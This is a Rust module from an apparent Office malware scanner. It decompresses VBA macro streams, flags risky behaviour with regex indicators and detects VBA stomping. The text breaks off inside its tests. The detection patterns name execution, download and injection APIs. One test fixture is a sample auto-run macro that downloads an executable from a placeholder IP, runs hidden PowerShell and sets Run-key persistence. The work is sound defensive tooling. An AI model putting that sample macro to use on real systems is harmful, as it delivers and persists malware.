//! Reads the VBA macros of an Office file and looks at what they do.
//!
//! A VBA project is a storage in an OLE file. Its `dir` stream lists the modules, and each
//! module is a stream that holds the source of the macro in a packed form. The source is
//! unpacked and searched for what macros in harmful documents do: start by themselves, run
//! programs, load files from the network, call Windows directly.

use crate::cfb;
use crate::document::{DocumentFeatures, Macro};
use regex::Regex;

/// Whether the compiled form of every module is put into the report.
pub static SHOW_PCODE: std::sync::atomic::AtomicBool = std::sync::atomic::AtomicBool::new(false);

/// The largest source of one module that is unpacked.
const LARGEST_SOURCE: usize = 8 << 20;
/// How many characters of the source of one module are put into the report.
pub const MOST_SOURCE_REPORTED: usize = 100_000;
/// The most modules of one project that are read.
const MOST_MODULES: usize = 2_000;

/// Unpacks a packed stream of a VBA project. What can be unpacked of a broken stream is
/// given back. `None` if the bytes do not start as such a stream does.
pub fn decompress(data: &[u8], limit: usize) -> Option<Vec<u8>> {
    if data.first() != Some(&1) {
        return None;
    }
    let mut unpacked = Vec::new();
    let mut at = 1;
    while at + 2 <= data.len() && unpacked.len() < limit {
        let header = u16::from_le_bytes([data[at], data[at + 1]]);
        at += 2;
        if header & 0x8000 == 0 {
            // A chunk that is not packed: 4096 bytes as they are
            let end = (at + 4096).min(data.len());
            unpacked.extend_from_slice(&data[at..end]);
            at = end;
            continue;
        }
        let end = (at + (header & 0x0fff) as usize + 1).min(data.len());
        let chunk_start = unpacked.len();
        'chunk: while at < end {
            let flags = data[at];
            at += 1;
            for bit in 0..8 {
                if at >= end {
                    break;
                }
                if flags >> bit & 1 == 0 {
                    unpacked.push(data[at]);
                    at += 1;
                    continue;
                }
                if at + 2 > end {
                    break 'chunk;
                }
                // A copy of bytes that were unpacked before. How many bits of the token give
                // the distance depends on how much of the chunk is unpacked
                let token = u16::from_le_bytes([data[at], data[at + 1]]) as usize;
                at += 2;
                let done = unpacked.len() - chunk_start;
                let mut bits = 4;
                while (1usize << bits) < done && bits < 12 {
                    bits += 1;
                }
                let length = (token & (0xffff >> bits)) + 3;
                let distance = (token >> (16 - bits)) + 1;
                if distance > done {
                    break 'chunk;
                }
                for _ in 0..length {
                    unpacked.push(unpacked[unpacked.len() - distance]);
                }
            }
        }
        at = end;
    }
    unpacked.truncate(limit);
    Some(unpacked)
}

/// Text as the bytes of a Windows code page say it. Every byte becomes one character, which
/// keeps the words of the language as they are.
fn text(bytes: &[u8]) -> String {
    bytes.iter().map(|&byte| byte as char).collect()
}

/// A module as the `dir` stream lists it.
#[derive(Debug, Default, Clone, PartialEq)]
struct Listed {
    name: String,
    stream: String,
    /// Where in the stream the packed source starts.
    offset: usize,
}

/// The modules that an unpacked `dir` stream lists.
fn listed(dir: &[u8]) -> Vec<Listed> {
    let mut modules = Vec::new();
    let mut module: Option<Listed> = None;
    let mut at = 0;
    while at + 6 <= dir.len() && modules.len() < MOST_MODULES {
        let id = u16::from_le_bytes([dir[at], dir[at + 1]]);
        let mut size =
            u32::from_le_bytes([dir[at + 2], dir[at + 3], dir[at + 4], dir[at + 5]]) as usize;
        if id == 0x0009 {
            size = 6; // the version record states 4 and has 6 bytes
        }
        at += 6;
        let Some(data) = dir.get(at..at.saturating_add(size)) else {
            break;
        };
        at += size;
        let wide = || {
            let units: Vec<u16> = data
                .chunks_exact(2)
                .map(|pair| u16::from_le_bytes([pair[0], pair[1]]))
                .collect();
            String::from_utf16_lossy(&units)
        };
        match id {
            0x0019 => {
                modules.extend(module.take());
                module = Some(Listed {
                    name: text(data),
                    ..Listed::default()
                });
            }
            0x0047 => {
                if let Some(module) = module.as_mut().filter(|_| !data.is_empty()) {
                    module.name = wide();
                }
            }
            0x001a => {
                if let Some(module) = module.as_mut() {
                    module.stream = text(data);
                }
            }
            0x0032 => {
                if let Some(module) = module.as_mut().filter(|_| !data.is_empty()) {
                    module.stream = wide();
                }
            }
            0x0031 if data.len() >= 4 => {
                if let Some(module) = module.as_mut() {
                    module.offset =
                        u32::from_le_bytes([data[0], data[1], data[2], data[3]]) as usize;
                }
            }
            0x002b => modules.extend(module.take()),
            _ => {}
        }
    }
    modules.extend(module);
    modules
}

/// Whether an unpacked `dir` stream says that the project is one of 64-bit Office.
fn is_64bit(dir: &[u8]) -> bool {
    let mut at = 0;
    while at + 6 <= dir.len() {
        let id = u16::from_le_bytes([dir[at], dir[at + 1]]);
        let size = match id {
            0x0009 => 6,
            _ => u32::from_le_bytes([dir[at + 2], dir[at + 3], dir[at + 4], dir[at + 5]]) as usize,
        };
        at += 6;
        let Some(data) = dir.get(at..at.saturating_add(size)) else {
            break;
        };
        if id == 0x0001 {
            return data.first() == Some(&3);
        }
        at += size;
    }
    false
}

/// The compiled form of each module of a project, taken apart: the name of the module and
/// what its instructions say. Empty if the compiled form of any module cannot be read to
/// its end, or if there is none: then nothing can be said from it.
fn compiled_modules(file: &cfb::File, storage: &str) -> Vec<(String, crate::pcode::Module)> {
    let path = |name: &str| match storage.is_empty() {
        true => name.to_string(),
        false => format!("{storage}/{name}"),
    };
    let read = |name: &str| {
        file.stream(&path(name))
            .map(|entry| file.read(entry, LARGEST_SOURCE))
    };
    let (Some(project), Some(dir)) = (
        read("_VBA_PROJECT"),
        read("dir").and_then(|dir| decompress(&dir, LARGEST_SOURCE)),
    ) else {
        return Vec::new();
    };
    let names = crate::pcode::identifiers(&project);
    let wide = is_64bit(&dir);
    let mut modules = Vec::new();
    for module in listed(&dir) {
        let Some(stream) = read(&module.stream) else {
            return Vec::new();
        };
        let taken = crate::pcode::disassemble(&stream, &project, &names, wide);
        if !taken.complete {
            return Vec::new();
        }
        modules.push((module.name, taken));
    }
    match modules
        .iter()
        .any(|(_, module)| module.lines.iter().any(|line| !line.is_empty()))
    {
        true => modules,
        false => Vec::new(),
    }
}

/// Whether a source does nothing: it has only empty lines, attributes, options and comments.
fn has_no_statement(source: &str) -> bool {
    source.lines().all(|line| {
        let line = line.trim().to_ascii_lowercase();
        line.is_empty()
            || line.starts_with('\'')
            || ["attribute ", "option ", "rem "]
                .iter()
                .any(|start| line.starts_with(start))
    })
}

/// What the compiled form of a module has that its source does not: texts in quote marks,
/// which are whole in the compiled form, and, if the source has no statement at all, the
/// names that the instructions use. Names are not compared with a source that has
/// statements: the place of a name in the list of the project changes with the version of
/// Office, and a name that is read from the wrong place would be said to be missing.
fn only_in_pcode(module: &crate::pcode::Module, source: &str) -> Vec<String> {
    let source = source.to_ascii_lowercase();
    let is_word = |byte: Option<&u8>| {
        byte.is_some_and(|byte| byte.is_ascii_alphanumeric() || *byte == b'_' || *byte >= 0x80)
    };
    let has_word = |word: &str| {
        let word = word.to_ascii_lowercase();
        source.match_indices(&word).any(|(at, _)| {
            !is_word(
                at.checked_sub(1)
                    .and_then(|before| source.as_bytes().get(before)),
            ) && !is_word(source.as_bytes().get(at + word.len()))
        })
    };
    let mut missing = Vec::new();
    // A source with nothing in it, and a compiled form that calls procedures or makes
    // objects: the source was emptied. The names say what is called
    let does = |instruction: &String| {
        [
            "ArgsCall",
            "ArgsMemCall",
            "ArgsLd",
            "ArgsMemLd",
            "New",
            "FuncDefn",
        ]
        .iter()
        .any(|start| instruction.starts_with(start))
    };
    if has_no_statement(&source)
        && module
            .lines
            .iter()
            .flatten()
            .filter(|line| does(line))
            .count()
            >= 2
    {
        for name in &module.names {
            let is_name = name
                .chars()
                .next()
                .is_some_and(|first| first.is_alphabetic() || first == '_')
                && !name.starts_with("id_");
            if is_name && !has_word(name) {
                missing.push(name.clone());
            }
        }
    }
    // A name that only a macro that does harm needs, and that an instruction uses: such a
    // name is not read from the wrong place by chance
    for name in &module.names {
        let known = COMPILED_WORDS
            .iter()
            .any(|word| word.eq_ignore_ascii_case(name));
        if known && !has_word(name) && !missing.contains(name) {
            missing.push(name.clone());
        }
    }
    for text in &module.texts {
        let written = text.replace('"', "\"\"").to_ascii_lowercase();
        if text.trim().len() >= 3 && !source.contains(&written) {
            let shown = format!("\"{}\"", text.chars().take(60).collect::<String>());
            if !missing.contains(&shown) {
                missing.push(shown);
            }
        }
    }
    missing
}

/// The modules of the VBA project in the storage `storage`: the name and the source of each.
pub fn modules(file: &cfb::File, storage: &str) -> Vec<(String, String)> {
    let path = |name: &str| match storage.is_empty() {
        true => name.to_string(),
        false => format!("{storage}/{name}"),
    };
    let mut found = Vec::new();
    let dir = file
        .stream(&path("dir"))
        .and_then(|entry| decompress(&file.read(entry, LARGEST_SOURCE), LARGEST_SOURCE))
        .unwrap_or_default();
    for module in listed(&dir) {
        let Some(entry) = file.stream(&path(&module.stream)) else {
            continue;
        };
        let bytes = file.read(entry, LARGEST_SOURCE);
        let source = bytes
            .get(module.offset..)
            .and_then(|packed| decompress(packed, LARGEST_SOURCE));
        if let Some(source) = source {
            found.push((module.name, text(&source)));
        }
    }
    if !found.is_empty() {
        return found;
    }
    // The list could not be read, or it was changed to mislead: the source of a module is
    // found by how it starts. Packed, the first line of every module reads "\0Attribut"
    for entry in &file.entries {
        let lower = entry.name.to_ascii_lowercase();
        if !entry.is_stream
            || !entry.storage().eq_ignore_ascii_case(storage)
            || lower == "dir"
            || lower.starts_with("_vba_project")
            || lower.starts_with("__srp_")
        {
            continue;
        }
        let bytes = file.read(entry, LARGEST_SOURCE);
        let start = bytes
            .windows(9)
            .position(|window| window == b"\0Attribut")
            .filter(|&at| at >= 3 && bytes[at - 3] == 1);
        if let Some(source) = start.and_then(|at| decompress(&bytes[at - 3..], LARGEST_SOURCE)) {
            found.push((entry.name.clone(), text(&source)));
        }
    }
    found
}

/// The compiled form of the macros of the project: the list of names that all modules share,
/// and what each module has before its source. Office runs this form, and not the source,
/// when the file is opened with the version of Office that wrote it.
fn compiled(file: &cfb::File, storage: &str) -> Vec<u8> {
    let path = |name: &str| match storage.is_empty() {
        true => name.to_string(),
        false => format!("{storage}/{name}"),
    };
    let mut bytes = file
        .stream(&path("_VBA_PROJECT"))
        .map(|entry| file.read(entry, LARGEST_SOURCE))
        .unwrap_or_default();
    let dir = file
        .stream(&path("dir"))
        .and_then(|entry| decompress(&file.read(entry, LARGEST_SOURCE), LARGEST_SOURCE))
        .unwrap_or_default();
    for module in listed(&dir) {
        if let Some(entry) = file.stream(&path(&module.stream)) {
            let stream = file.read(entry, LARGEST_SOURCE);
            bytes.push(0);
            bytes.extend(&stream[..module.offset.min(stream.len())]);
        }
        if bytes.len() > LARGEST_SOURCE {
            break;
        }
    }
    bytes
}

/// The words that tell what a macro does and that are looked for in its compiled form.
const COMPILED_WORDS: &[&str] = &[
    "Shell",
    "ShellExecute",
    "ShellExecuteA",
    "WinExec",
    "CreateObject",
    "GetObject",
    "URLDownloadToFile",
    "URLDownloadToFileA",
    "VirtualAlloc",
    "VirtualProtect",
    "RtlMoveMemory",
    "CreateThread",
    "WriteProcessMemory",
    "CreateRemoteThread",
    "WScript.Shell",
    "powershell",
    "cmd.exe",
    "AutoOpen",
    "Auto_Open",
    "AutoExec",
    "Document_Open",
    "Workbook_Open",
];

/// The words of `COMPILED_WORDS` that are in the compiled form of the macros and not in
/// their source. A word counts where no letter or digit is next to it, written in one byte
/// or in two bytes a character.
fn only_compiled(compiled: &[u8], sources: &str) -> Vec<&'static str> {
    let lower: Vec<u8> = compiled.to_ascii_lowercase();
    let sources = sources.to_ascii_lowercase();
    let is_word =
        |byte: Option<&u8>| byte.is_some_and(|byte| byte.is_ascii_alphanumeric() || *byte == b'_');
    let mut found = Vec::new();
    for word in COMPILED_WORDS {
        let narrow = word.to_ascii_lowercase().into_bytes();
        if sources.contains(&word.to_ascii_lowercase()) {
            continue;
        }
        let wide: Vec<u8> = narrow.iter().flat_map(|&byte| [byte, 0]).collect();
        let in_narrow = lower.windows(narrow.len()).enumerate().any(|(at, window)| {
            window == narrow
                && !is_word(at.checked_sub(1).and_then(|before| lower.get(before)))
                && !is_word(lower.get(at + narrow.len()))
        });
        let in_wide = || {
            lower.windows(wide.len()).enumerate().any(|(at, window)| {
                window == wide
                    && !is_word(at.checked_sub(2).and_then(|before| lower.get(before)))
                    && !is_word(lower.get(at + wide.len()))
            })
        };
        if in_narrow || in_wide() {
            found.push(*word);
        }
    }
    found
}

/// What is searched in the source of a macro: the name of the indicator, what it says, its
/// weight and the pattern.
const SEARCHED: &[(&str, &str, i64, &str)] = &[
    (
        "auto_run_macro",
        "A macro runs by itself when the file is opened or closed",
        3,
        r"(?im)^[ \t]*(?:(?:public|private|friend|static)[ \t]+)*(?:sub|function)[ \t]+((?:auto_?(?:open|close|exec|exit|new)|document_?(?:open|close|new|beforeclose)|workbook_(?:open|activate|beforeclose|close|windowactivate)|app_(?:documentopen|workbookopen)|\w+_(?:layout|painted)))\b",
    ),
    (
        "macro_runs_program",
        "A macro can run a program or a command",
        5,
        r#"(?i)(\b(?:shell|shellexecute[aw]?|shellexecuteex[aw]?|winexec|createprocess[aw]?|macscript|applescripttask)\b|wscript\.shell|shell\.application|win32_process(?:startup)?|\bpowershell(?:\.exe)?\b|\bcmd(?:\.exe)?[ \t]+/[ck]\b|\bcmd\.exe\b|\bmshta\b|\brundll32\b|\bregsvr32\b|\bcertutil\b|\bbitsadmin\b|\bwscript\.exe\b|\bcscript\b|\bschtasks\b|\bmsiexec\b)"#,
    ),
    (
        "macro_downloads",
        "A macro can load content from the network",
        4,
        r"(?i)(urldownloadtofile[aw]?|msxml2\.(?:server)?xmlhttp(?:\.\d\.\d)?|microsoft\.xmlhttp|winhttp\.winhttprequest(?:\.\d\.\d)?|\binternetopen(?:url)?[aw]?\b|\binternetreadfile\b|net\.webclient|\bdownloadfile\b|\bdownloadstring\b|invoke-webrequest|adodb\.stream|\bbitstransfer\b)",
    ),
    (
        "macro_injects_code",
        "A macro calls the Windows functions that are used to load and run code in memory",
        6,
        r"(?i)\b(virtualalloc(?:ex)?|virtualprotect(?:ex)?|writeprocessmemory|createremotethread|createthread|ntwritevirtualmemory|ntallocatevirtualmemory|queueuserapc|rtlcreateuserthread|enumsystemlocales[aw]?|heapcreate)\b",
    ),
    (
        "macro_changes_security",
        "A macro changes or reads the macro security settings of Office",
        5,
        r"(?i)(\bvbawarnings\b|\baccessvbom\b|\bprotectedview\b|disableattachmentsinpv|disableinternetfilesinpv|disableunsafelocationsinpv)",
    ),
    (
        "macro_persistence",
        "A macro can make something start again with Windows",
        3,
        r"(?i)(currentversion\\run(?:once)?\b|\\start menu\\programs\\startup|\.regwrite\b|\bregwrite\b)",
    ),
    (
        "macro_calls_windows",
        "A macro declares functions of Windows libraries",
        0,
        r#"(?im)^[ \t]*(?:(?:public|private)[ \t]+)?declare[ \t]+(?:ptrsafe[ \t]+)?(?:function|sub)[ \t]+(\w+[ \t]+lib[ \t]+"[^"\r\n]+")"#,
    ),
    (
        "macro_writes_file",
        "A macro can write or copy files",
        1,
        r"(?i)(\bfor[ \t]+(?:output|binary|append)\b|\.savetofile\b|\.createtextfile\b|\bfilecopy\b|scripting\.filesystemobject)",
    ),
];

fn patterns() -> &'static Vec<Regex> {
    static PATTERNS: std::sync::OnceLock<Vec<Regex>> = std::sync::OnceLock::new();
    PATTERNS.get_or_init(|| {
        SEARCHED
            .iter()
            .map(|searched| Regex::new(searched.3).expect("a fixed pattern"))
            .collect()
    })
}

/// Reads the VBA project in the storage `storage` and notes what its macros do. `within`
/// says where the project is, for the report.
pub fn examine(features: &mut DocumentFeatures, within: &str, file: &cfb::File, storage: &str) {
    let placed = |text: String| match within.is_empty() {
        true => text,
        false => format!("{within}: {text}"),
    };
    // A module without a line of its own, as every sheet has one, is left out
    let is_empty = |source: &str| {
        source.lines().all(|line| {
            let line = line.trim();
            line.is_empty() || line.to_ascii_lowercase().starts_with("attribute ")
        })
    };
    let found = modules(file, storage);
    // The source is what is shown and searched, and the compiled form is what runs. A word
    // that the compiled form alone has tells that the source was changed or emptied afterwards
    let sources: String = found
        .iter()
        .map(|(_, source)| source.as_str())
        .collect::<Vec<_>>()
        .join("\n");
    // The compiled form is taken apart where it can be. Then what its instructions use is
    // compared with the source of each module, which is exact. Where it cannot be read, the
    // words in it are compared, which also finds names that were only deleted
    let taken = compiled_modules(file, storage);
    let mut differing: Vec<(String, Vec<String>)> = Vec::new();
    for (name, module) in &taken {
        let source = found
            .iter()
            .find(|(known, _)| known == name)
            .map_or("", |(_, source)| source.as_str());
        let missing = only_in_pcode(module, source);
        if !missing.is_empty() {
            differing.push((name.clone(), missing));
        }
    }
    let compiled = compiled(file, storage);
    let stomped = match taken.is_empty() {
        true => only_compiled(&compiled, &sources),
        false => Vec::new(),
    };
    if !differing.is_empty() {
        let description = "The compiled form of the macros, which is what Office runs, has texts and calls that their source does not have: the source was replaced, changed or emptied to mislead (VBA stomping)";
        for (name, missing) in &differing {
            let shown: Vec<&str> = missing.iter().take(8).map(String::as_str).collect();
            features.found(
                "vba_stomping",
                description,
                7,
                &placed(format!(
                    "{name}: only in the compiled form: {}",
                    shown.join(", ")
                )),
            );
        }
        features.search(&compiled);
        // What the compiled form does is searched like a source: the lines that name a
        // procedure, the names that are used and the texts
        for (name, module) in &taken {
            let mut shown = String::new();
            for instruction in module.lines.iter().flatten() {
                if let Some(procedure) = instruction.strip_prefix("FuncDefn (") {
                    shown += procedure.strip_suffix(')').unwrap_or(procedure);
                    shown.push('\n');
                }
            }
            shown += &module.names.join(" ");
            shown.push('\n');
            shown += &module.texts.join("\n");
            for (searched, pattern) in SEARCHED.iter().zip(patterns()) {
                for captured in pattern.captures_iter(&shown) {
                    let what = captured.get(1).map_or("", |group| group.as_str());
                    features.found(
                        searched.0,
                        searched.1,
                        searched.2,
                        &format!("{name} (compiled form): {what}"),
                    );
                }
            }
            features.text.push_str(&shown);
            features.text.push('\n');
        }
    }
    if !stomped.is_empty() {
        features.found(
            "vba_stomping",
            "The compiled form of the macros has words that their source does not have: the source may have been replaced or emptied to mislead (VBA stomping). Names of macros that were deleted can stay behind as well",
            5,
            &placed(stomped.join(", ")),
        );
        // What the source does not show: the URLs in the compiled form
        features.search(&compiled);
    }
    let stomped_or_differing = !stomped.is_empty() || !differing.is_empty();
    if found.is_empty() {
        features.found("vba_macros", "The file holds VBA macros", 5, storage);
        features.analysis_notes.push(placed(
            "the source of the macros could not be read".to_string(),
        ));
        return;
    }
    if found.iter().all(|(_, source)| is_empty(source)) && !stomped_or_differing {
        features.found(
            "empty_vba_project",
            "The file has a VBA project without a line of macro in it",
            0,
            storage,
        );
        return;
    }
    features.found("vba_macros", "The file holds VBA macros", 5, storage);
    let patterns = patterns();
    let hidden = Regex::new(r"(?i)\b(?:chrw?|chrb)\$?[ \t]*\(").expect("a fixed pattern");
    let reversed = Regex::new(r"(?i)\b(strreverse|callbyname)\b").expect("a fixed pattern");
    let packed = Regex::new(r"[A-Za-z0-9+/=]{300,}").expect("a fixed pattern");
    // A line that ends in a space and an underscore goes on in the next line
    let continued = Regex::new(r"[ \t]_[ \t]*\r?\n[ \t]*").expect("a fixed pattern");
    // `Sub` or `Function` with the name on the next line: no editor and no person writes that
    let split = Regex::new(
        r"(?im)^[ \t]*(?:(?:public|private|friend|static)[ \t]+)*(?:sub|function)[ \t]+_[ \t]*\r?\n",
    )
    .expect("a fixed pattern");
    // One or two characters taken out of a text at a place that is written as a number
    let picked = Regex::new(
        r"(?i)\bmid\$?[ \t]*\((?:[^(),\r\n]|\([^()\r\n]*\)){1,120},[ \t]*\d+[ \t]*,[ \t]*[12][ \t]*\)",
    )
    .expect("a fixed pattern");

    for (name, source) in found {
        let listing = taken
            .iter()
            .find(|(known, _)| *known == name)
            .filter(|_| {
                !differing.is_empty() || SHOW_PCODE.load(std::sync::atomic::Ordering::Relaxed)
            })
            .map(|(_, module)| {
                module
                    .listing()
                    .chars()
                    .take(MOST_SOURCE_REPORTED)
                    .collect::<String>()
            })
            .unwrap_or_default();
        if is_empty(&source) && listing.is_empty() {
            continue;
        }
        // The source is searched as Office reads it: with the lines that go on in the next
        // line put together. A macro that has `Sub _` in one line and `Document_Open()` in
        // the next runs when the file is opened like any other
        let joined = continued.replace_all(&source, " ");
        for (searched, pattern) in SEARCHED.iter().zip(patterns) {
            for captured in pattern.captures_iter(&joined) {
                let what = captured.get(1).map_or("", |group| group.as_str());
                let what = what.split_whitespace().collect::<Vec<_>>().join(" ");
                features.found(
                    searched.0,
                    searched.1,
                    searched.2,
                    &format!("{name}: {what}"),
                );
            }
        }
        // Text that is put together from single characters, turned around or packed
        let characters = hidden.find_iter(&source).count();
        let mut ways = Vec::new();
        // Many of them for the length of the source: a long macro has some for line ends
        if characters >= 20 && characters * 500 >= source.len() {
            ways.push(format!("{characters} calls of Chr"));
        }
        ways.extend(reversed.find(&source).map(|way| way.as_str().to_string()));
        let declarations = split.find_iter(&source).count();
        if declarations > 0 {
            ways.push(format!(
                "{declarations} procedure(s) with the name on the line after Sub or Function"
            ));
        }
        let picks = picked.find_iter(&joined).count();
        if picks >= 20 {
            ways.push(format!(
                "{picks} pieces of one or two characters taken with Mid"
            ));
        }
        if let Some(long) = packed.find(&source) {
            ways.push(format!("a packed text of {} characters", long.len()));
        }
        if !ways.is_empty() {
            features.found(
                "macro_obfuscation",
                "A macro hides its text: it is put together from single characters, turned around or packed",
                2,
                &format!("{name}: {}", ways.join(", ")),
            );
        }

        features.text.push_str(&source);
        features.text.push('\n');
        let cut: String = source.chars().take(MOST_SOURCE_REPORTED).collect();
        // Every character of the source is one byte of the module
        let bytes: Vec<u8> = source.chars().map(|character| character as u8).collect();
        if bytes.len() > MOST_SOURCE_REPORTED {
            features.analysis_notes.push(placed(format!(
                "the source of {name} is longer than {MOST_SOURCE_REPORTED} characters: the report has its start"
            )));
        }
        features.macros.push(Macro {
            name: placed(name),
            size: bytes.len() as u64,
            sha256: crate::sha256_digest(&bytes),
            source: cut,
            bytes: match crate::document::KEEP_BYTES.load(std::sync::atomic::Ordering::Relaxed) {
                true => bytes,
                false => Vec::new(),
            },
            pcode: listing,
        });
    }
}

#[cfg(test)]
pub mod samples {
    //! VBA projects for tests.

    /// Packs bytes as a VBA project does, without looking for repeats.
    pub fn compress(data: &[u8]) -> Vec<u8> {
        let mut packed = vec![1u8];
        for chunk in data.chunks(3000) {
            let mut body = Vec::new();
            for eight in chunk.chunks(8) {
                body.push(0);
                body.extend(eight);
            }
            let header = 0xb000 | (body.len() as u16 - 1);
            packed.extend(header.to_le_bytes());
            packed.extend(body);
        }
        packed
    }

    fn record(id: u16, data: &[u8]) -> Vec<u8> {
        let mut record = id.to_le_bytes().to_vec();
        record.extend((data.len() as u32).to_le_bytes());
        record.extend(data);
        record
    }

    /// The streams of a VBA project with the given modules: the name and the source of each.
    /// The streams are named as they are inside the storage `storage`.
    pub fn project(storage: &str, modules: &[(&str, &str)]) -> Vec<(String, Vec<u8>)> {
        let mut dir = record(0x0001, &1u32.to_le_bytes());
        dir.extend(record(0x0003, &1252u16.to_le_bytes()));
        // The version record states 4 bytes and has 6
        dir.extend([9, 0, 4, 0, 0, 0, 1, 0, 0, 0, 2, 0]);
        dir.extend(record(0x000f, &(modules.len() as u16).to_le_bytes()));
        let mut streams = Vec::new();
        for (name, source) in modules {
            let wide: Vec<u8> = name
                .encode_utf16()
                .flat_map(|unit| unit.to_le_bytes())
                .collect();
            dir.extend(record(0x0019, name.as_bytes()));
            dir.extend(record(0x0047, &wide));
            dir.extend(record(0x001a, name.as_bytes()));
            dir.extend(record(0x0032, &wide));
            // Before the source are bytes of the compiled macro
            dir.extend(record(0x0031, &7u32.to_le_bytes()));
            dir.extend(record(0x0021, &[]));
            dir.extend(record(0x002b, &[]));
            let mut stream = b"compile".to_vec();
            stream.extend(compress(source.as_bytes()));
            streams.push((format!("{storage}/{name}"), stream));
        }
        dir.extend(record(0x0010, &[]));
        streams.push((format!("{storage}/dir"), compress(&dir)));
        streams.push((format!("{storage}/_VBA_PROJECT"), vec![0xcc, 0x61]));
        streams
    }

    /// An OLE file that is nothing but a VBA project, as `vbaProject.bin` is.
    pub fn project_file(modules: &[(&str, &str)]) -> Vec<u8> {
        let streams = project("VBA", modules);
        let streams: Vec<(&str, &[u8])> = streams
            .iter()
            .map(|(name, bytes)| (name.as_str(), bytes.as_slice()))
            .collect();
        crate::cfb::samples::ole(&streams)
    }
}

#[cfg(test)]
mod tests {
    use super::samples::{compress, project_file};
    use super::*;

    fn hex(text: &str) -> Vec<u8> {
        let digits: Vec<u8> = text.bytes().filter(u8::is_ascii_hexdigit).collect();
        digits
            .chunks(2)
            .map(|pair| u8::from_str_radix(std::str::from_utf8(pair).unwrap(), 16).unwrap())
            .collect()
    }

    fn ids(features: &DocumentFeatures) -> Vec<&str> {
        features
            .indicators
            .iter()
            .map(|indicator| indicator.id.as_str())
            .collect()
    }

    fn examined(modules: &[(&str, &str)]) -> DocumentFeatures {
        let data = project_file(modules);
        let file = cfb::File::open(&data).unwrap();
        let mut features = DocumentFeatures::default();
        examine(&mut features, "", &file, "VBA");
        // That there are macros is said in every case
        features
            .indicators
            .retain(|indicator| indicator.id != "vba_macros");
        features
    }

    #[test]
    fn packed_streams_are_unpacked() {
        // The two examples of the description of the format
        let normal = hex(
            "01 2F B0 00 23 61 61 61 62 63 64 65 82 66 00 70 61 67 68 69 6A 01 38 08 61 6B 6C 00 30 6D 6E 6F 70 06 71 02 70 04 10 72 73 74 75 76 10 77 78 79 7A 00 3C",
        );
        assert_eq!(
            decompress(&normal, 1 << 20).unwrap(),
            b"#aaabcdefaaaaghijaaaaaklaaamnopqaaaaaaaaaaaarstuvwxyzaaa"
        );
        let repeated = hex("01 03 B0 02 61 45 00");
        assert_eq!(decompress(&repeated, 1 << 20).unwrap(), [b'a'; 73]);
        assert_eq!(decompress(&repeated, 10).unwrap(), [b'a'; 10]);

        // A chunk that is not packed, and more than one chunk
        let mut raw = vec![1u8, 0xff, 0x3f];
        raw.extend([b'x'; 4096]);
        raw.extend(&compress(b"end")[1..]);
        let unpacked = decompress(&raw, 1 << 20).unwrap();
        assert_eq!(unpacked.len(), 4099);
        assert!(unpacked.ends_with(b"xend"));
        let long: Vec<u8> = (0..10_000u32).map(|number| (number % 97) as u8).collect();
        assert_eq!(decompress(&compress(&long), 1 << 20).unwrap(), long);

        // Broken streams
        assert!(decompress(b"", 10).is_none());
        assert!(decompress(b"\x02abc", 10).is_none());
        assert_eq!(
            decompress(&[1, 0x03, 0xb0, 0x02, 0x61, 0x45], 100).unwrap(),
            b"a"
        );
        assert_eq!(
            decompress(&[1, 0x02, 0xb0, 0x01, 0x45, 0x00], 100).unwrap(),
            b""
        );
        for length in 0..normal.len() {
            decompress(&normal[..length], 1 << 20);
        }
    }

    #[test]
    fn the_modules_of_a_project_are_read() {
        let features = examined(&[
            ("ThisDocument", "Attribute VB_Name = \"ThisDocument\"\r\n"),
            (
                "Module1",
                "Attribute VB_Name = \"Module1\"\r\nSub Hello()\r\n  MsgBox \"Hello\"\r\nEnd Sub\r\n",
            ),
        ]);
        assert_eq!(ids(&features), Vec::<&str>::new());
        // The module that has only the lines that every module has is left out
        assert_eq!(features.macros.len(), 1);
        let empty = examined(&[("Sheet1", "Attribute VB_Name = \"Sheet1\"\r\n\r\n")]);
        assert_eq!(ids(&empty), ["empty_vba_project"]);
        assert!(empty.macros.is_empty());
        assert_eq!(features.macros[0].name, "Module1");
        assert!(features.macros[0].source.contains("MsgBox \"Hello\""));
        assert_eq!(features.macros[0].size, 71);
        assert_eq!(features.macros[0].sha256.len(), 64);
        assert!(features.text.contains("Sub Hello()"));
    }

    #[test]
    fn what_macros_do_is_noted() {
        let source = r#"Attribute VB_Name = "NewMacros"
Private Declare PtrSafe Function URLDownloadToFileA Lib "urlmon" (ByVal a As Long) As Long
Sub AutoOpen()
    Dim sh As Object
    Set sh = CreateObject("WScript.Shell")
    URLDownloadToFileA 0, "http://198.51.100.7/a.exe", Environ("TEMP") & "\a.exe", 0, 0
    sh.Run "powershell -w hidden -enc AAAA", 0
    sh.RegWrite "HKCU\Software\Microsoft\Windows\CurrentVersion\Run\x", "a.exe"
End Sub
Private Sub Document_Open()
    AutoOpen
End Sub
"#;
        let features = examined(&[("NewMacros", source)]);
        assert_eq!(
            ids(&features),
            [
                "auto_run_macro",
                "macro_runs_program",
                "macro_downloads",
                "macro_persistence",
                "macro_calls_windows"
            ]
        );
        assert_eq!(
            features.indicators[0].evidence,
            ["NewMacros: AutoOpen", "NewMacros: Document_Open"]
        );
        assert_eq!(
            features.indicators[4].evidence,
            ["NewMacros: URLDownloadToFileA Lib \"urlmon\""]
        );
        assert!(features.text.contains("http://198.51.100.7/a.exe"));

        // Words inside other words are not taken for them
        let harmless = "Attribute VB_Name = \"M\"\r\nSub Reshell()\r\n  x = Shell32Count + AutoOpenCount\r\n  ' cmdline for output\r\nEnd Sub\r\n";
        assert_eq!(ids(&examined(&[("M", harmless)])), ["macro_writes_file"]);
    }

    /// A project that Excel compiled, from the test files of Apache POI, and the same project
    /// with another source put in the place of the source of `Module1`.
    const COMPILED: &[u8] = include_bytes!("../tests/data/pcode_project.bin");

    fn with_source(source: &str) -> Vec<u8> {
        let file = cfb::File::open(COMPILED).unwrap();
        let mut streams: Vec<(String, Vec<u8>)> = file
            .entries
            .iter()
            .filter(|entry| entry.is_stream)
            .map(|entry| (entry.path.clone(), file.read(entry, 1 << 20)))
            .collect();
        let dir = decompress(
            &streams
                .iter()
                .find(|(path, _)| path == "VBA/dir")
                .unwrap()
                .1,
            1 << 20,
        )
        .unwrap();
        let module = listed(&dir)
            .into_iter()
            .find(|module| module.name == "Module1")
            .unwrap();
        let stream = &mut streams
            .iter_mut()
            .find(|(path, _)| *path == "VBA/Module1")
            .unwrap()
            .1;
        stream.truncate(module.offset);
        stream.extend(compress(source.as_bytes()));
        let streams: Vec<(&str, &[u8])> = streams
            .iter()
            .map(|(name, bytes)| (name.as_str(), bytes.as_slice()))
            .collect();
